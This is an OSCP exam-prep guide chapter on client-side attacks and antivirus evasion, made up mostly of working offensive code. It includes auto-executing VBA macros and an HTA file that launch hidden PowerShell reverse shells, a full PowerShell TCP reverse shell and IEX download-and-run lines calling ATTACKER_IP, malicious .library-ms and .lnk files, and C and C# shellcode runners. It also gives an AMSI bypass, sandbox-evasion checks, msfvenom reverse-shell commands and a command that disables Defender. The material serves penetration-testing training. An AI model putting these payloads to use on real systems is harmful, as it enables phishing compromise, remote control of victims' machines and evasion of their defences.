# 19. Client-Side Attacks & Antivirus Evasion

> OSCP tests the ability to craft client-side payloads and bypass basic AV.
> This section covers the offensive techniques required for the exam.

---

## 19.1 Client-Side Attack Concepts

| Concept | Description |
|---------|-------------|
| **Phishing** | Social engineering to deliver payloads via email/web |
| **Macro Payload** | Malicious VBA embedded in Office documents |
| **HTA (HTML Application)** | `.hta` files execute via `mshta.exe` — runs outside browser sandbox |
| **Windows Library Files** | `.library-ms` files that auto-connect to attacker WebDAV |
| **Shortcut Files (.lnk)** | Modified shortcuts that execute payloads on click |

---

## 19.2 Microsoft Office Macros (VBA)

### Basic Reverse Shell Macro

```vb
' ---- Paste into Macro Editor (Alt+F11 → ThisDocument) ----
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim str As String
    ' PowerShell reverse shell (base64 encoded for stealth)
    str = "powershell -nop -w hidden -e <BASE64_PAYLOAD>"
    Shell str, vbHide
End Sub
```

### Generate Base64 Payload

```bash
# Generate the PowerShell reverse shell command
cat <<'EOF' > rev.ps1
$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',443);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String );
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
EOF

# Base64 encode for -e flag (UTF-16LE for PowerShell)
cat rev.ps1 | iconv -t UTF-16LE | base64 -w 0
```

### Macro with String Splitting (AV Evasion)

```vb
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim str As String
    ' Split the command to avoid static signature detection
    str = "powershell -nop -w hidden -e "
    str = str + "SQBFAFgAKABOAGUAdwAtAE8A"  ' chunk 1
    str = str + "YgBqAGUAYwB0ACAATgBlAHQA"  ' chunk 2
    str = str + "LgBXAGUAYgBDAGwAaQBlAG4A"  ' chunk 3
    str = str + "dAApAC4ARABvAHcAbgBsAG8A"  ' chunk 4
    str = str + "YQBkAFMAdAByAGkAbgBnACgA"  ' chunk 5
    str = str + "JwBoAHQAdABwADoALwAvAEEA"  ' etc.
    str = str + "VABUWABBENUVSAF9JUAA6AD"
    str = str + "gAMAA4ADAALwBzAGgAZQBsAG"
    str = str + "wALgBwAHMAMQAnACkA"
    Shell str, vbHide
End Sub
```

### Macro using WMI (Alternative Execution)

```vb
Sub AutoOpen()
    Dim objProcess As Object
    Set objProcess = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
    objProcess.Create "powershell -nop -w hidden -e <BASE64>", Null, Null, pid
End Sub
```

### Saving Macro-Enabled Documents

```
File → Save As → Choose format:
  .docm  — Word Macro-Enabled Document
  .xlsm  — Excel Macro-Enabled Workbook
  .doc   — Legacy format (macros work, less suspicious extension)
```

---

## 19.3 HTA (HTML Application) Attacks

> HTA files run via `mshta.exe` — outside the browser sandbox, with full OS access.

### Basic HTA Reverse Shell

```html
<html>
<head>
<script language="VBScript">
    Dim objShell
    Set objShell = CreateObject("Wscript.Shell")
    objShell.Run "powershell -nop -w hidden -e <BASE64_PAYLOAD>", 0
    window.close
</script>
</head>
<body>
<p>Loading document...</p>
</body>
</html>
```

### Delivering HTA

```bash
# Host HTA on attacker web server
python3 -m http.server 80
# Victim navigates to: http://ATTACKER_IP/payload.hta

# Or use mshta directly (if you can execute commands)
mshta http://ATTACKER_IP/payload.hta
```

---

## 19.4 Windows Library Files (.library-ms)

> Trick the user into opening a folder that auto-connects to attacker's WebDAV.

### Setup WebDAV Server

```bash
# Install WebDAV utilities
pip3 install wsgidav

# Start WebDAV server hosting payloads
mkdir /home/kali/webdav
cp payload.lnk /home/kali/webdav/
wsgidav --host=0.0.0.0 --port=80 --root=/home/kali/webdav --auth=anonymous
```

### Create Library File

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
    <name>@windows.storage.dll,-34582</name>
    <version>6</version>
    <isLibraryPinned>true</isLibraryPinned>
    <iconReference>imageres.dll,-1003</iconReference>
    <templateInfo>
        <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
    </templateInfo>
    <searchConnectorDescriptionList>
        <searchConnectorDescription>
            <isDefaultSaveLocation>true</isDefaultSaveLocation>
            <isSupported>false</isSupported>
            <simpleLocation>
                <url>http://ATTACKER_IP</url>
            </simpleLocation>
        </searchConnectorDescription>
    </searchConnectorDescriptionList>
</libraryDescription>
```

### Create Malicious Shortcut (.lnk)

```powershell
# PowerShell script to create .lnk that runs payload
$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut("C:\Temp\automatic_configuration.lnk")
$lnk.TargetPath = "powershell.exe"
$lnk.Arguments = "-nop -w hidden -e <BASE64_PAYLOAD>"
$lnk.IconLocation = "C:\Windows\System32\shell32.dll,1"
$lnk.Description = "Automatic Configuration"
$lnk.Save()
```

---

## 19.5 Antivirus Evasion Fundamentals

### How AV Detects Malware

| Detection Method | How It Works | Bypass Approach |
|-----------------|-------------|-----------------|
| **Signature-based** | Compares file hash / byte patterns to known malware DB | Modify payload, encoding, obfuscation |
| **Heuristic-based** | Analyses code behaviour patterns | Change execution flow, API calls |
| **Behavioural** | Monitors runtime actions (process injection, network calls) | Delayed execution, sandbox detection |
| **AMSI** | Scans PowerShell/VBA/JScript at runtime | AMSI bypass, obfuscation |
| **Machine Learning** | Statistical analysis of file characteristics | Padding, signed binaries, custom code |

### Manual AV Evasion Techniques

#### 1. Custom Shellcode Runner (C)

```c
// shellcode_runner.c — compile: x86_64-w64-mingw32-gcc shellcode_runner.c -o runner.exe
#include <windows.h>
#include <stdio.h>

// msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=443 -f c
unsigned char buf[] = 
"\xfc\x48\x83\xe4\xf0\xe8..."  // paste shellcode here
;

int main() {
    // Allocate executable memory
    void *exec = VirtualAlloc(0, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    
    // Copy shellcode
    memcpy(exec, buf, sizeof(buf));
    
    // Execute
    ((void(*)())exec)();
    
    return 0;
}
```

```bash
# Cross-compile on Kali for Windows
x86_64-w64-mingw32-gcc shellcode_runner.c -o runner.exe
```

#### 2. PowerShell In-Memory Execution

```powershell
# Bypass: never touches disk — AV can't scan a file that doesn't exist
# Download and execute in memory
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')

# Or with Invoke-WebRequest
IEX (Invoke-WebRequest -Uri 'http://ATTACKER_IP/shell.ps1' -UseBasicParsing).Content
```

#### 3. AMSI Bypass

```powershell
# Classic AMSI bypass (may be signatured — obfuscate as needed)
$a = [Ref].Assembly.GetTypes() | ? {$_.Name -like "*iUtils"}
$b = $a.GetFields('NonPublic,Static') | ? {$_.Name -like "*Context"}
[IntPtr]$ptr = $b.GetValue($null)
[Int32[]]$buf = @(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $ptr, 1)

# After AMSI bypass, PowerShell payloads run without AMSI scanning
```

#### 4. Encoding & Obfuscation

```bash
# MSFvenom with encoding
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f exe -e x64/xor_dynamic -o shell.exe

# Multiple encoding iterations
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f raw -e x64/xor_dynamic -i 3 | \
msfvenom -a x64 --platform windows -f exe -o shell.exe

# Shellcode formats for custom loaders
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f c       # C array
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f csharp  # C# byte array
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f python  # Python string
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f ps1     # PowerShell
```

#### 5. Custom Shellcode Runner (C# / .NET)

```csharp
// ShellcodeRunner.cs — compile: csc /unsafe ShellcodeRunner.cs
using System;
using System.Runtime.InteropServices;

class Program
{
    [DllImport("kernel32.dll")]
    static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    
    [DllImport("kernel32.dll")]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
    [DllImport("kernel32.dll")]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    static void Main(string[] args)
    {
        // msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f csharp
        byte[] buf = new byte[] { 0xfc, 0x48, 0x83, 0xe4 /* ... */ };
        
        IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)buf.Length, 0x3000, 0x40);
        Marshal.Copy(buf, 0, addr, buf.Length);
        IntPtr hThread = CreateThread(IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
        WaitForSingleObject(hThread, 0xFFFFFFFF);
    }
}
```

#### 6. Sandbox Detection (Delay Execution)

```c
// Add sleep before payload execution — sandboxes have time limits
#include <windows.h>

int main() {
    // Sleep 60 seconds — sandbox will timeout and mark as clean
    Sleep(60000);
    
    // Check: is this a VM? (basic)
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return 0;  // likely sandbox
    
    // Check: enough RAM? (sandboxes often have < 2GB)
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2147483648) return 0;  // < 2GB = likely sandbox
    
    // Now execute shellcode...
    unsigned char buf[] = "\xfc\x48...";
    void *exec = VirtualAlloc(0, sizeof(buf), MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(exec, buf, sizeof(buf));
    ((void(*)())exec)();
    return 0;
}
```

---

## 19.6 Payload Delivery Methods

| Method | Description | Detection Risk |
|--------|-------------|---------------|
| Email attachment (.doc, .hta) | Classic phishing delivery | Medium — AV scans attachments |
| Web download (drive-by) | Host payload on web server | Low if hosted on trusted domain |
| USB drop | Physical delivery | Low — bypasses email filters |
| SMB share | Place on accessible share | Medium |
| WebDAV + .library-ms | Auto-connect folder trick | Low |
| Macro-enabled template | Remote template injection | Low |

### Remote Template Injection

```
# Victim opens .docx → it fetches macro-enabled template from attacker
1. Create malicious .dotm (template with macro)
2. Host on web server
3. Create clean .docx
4. Edit .docx (rename to .zip, modify word/_rels/settings.xml.rels)
5. Change Target to: http://ATTACKER_IP/template.dotm
6. Victim opens .docx → fetches and executes macro from remote template
```

---

## 19.7 Testing Payloads

```bash
# ---- DO NOT upload to VirusTotal (it shares with AV vendors) ----

# Use antiscan.me (no distribution to AV vendors)
# Or test locally against Windows Defender:

# Check file on disk
.\windows\system32\MpCmdRun.exe -Scan -ScanType 3 -File "C:\Temp\payload.exe"

# Check AV status
Get-MpComputerStatus
Get-MpThreatDetection

# Disable Defender (if you're admin — for testing only)
Set-MpPreference -DisableRealtimeMonitoring $true
```

---

## 19.8 OSCP-Specific Tips

1. **Macro payloads**: OSCP may provide a simulated user who opens documents. Keep macros simple.
2. **AV evasion**: The exam uses basic AV — custom shellcode runners usually bypass it.
3. **Don't over-engineer**: Start with the simplest approach (staged Meterpreter often works).
4. **Cross-compile on Kali**: Use `mingw` for C, `mono` for C# — avoid needing a Windows dev machine.
5. **Test payload connectivity first**: Ensure your listener can receive connections before social engineering.

---

## Examples

| File | Description |
|------|-------------|
| [examples/payload-generation-guide.md](examples/payload-generation-guide.md) | MSFvenom payloads & evasion techniques |

---

**← Previous: [18-pivoting-and-tunneling](../18-pivoting-and-tunneling/README.md)**
**→ Next: [20-exploit-development](../20-exploit-development/README.md)**
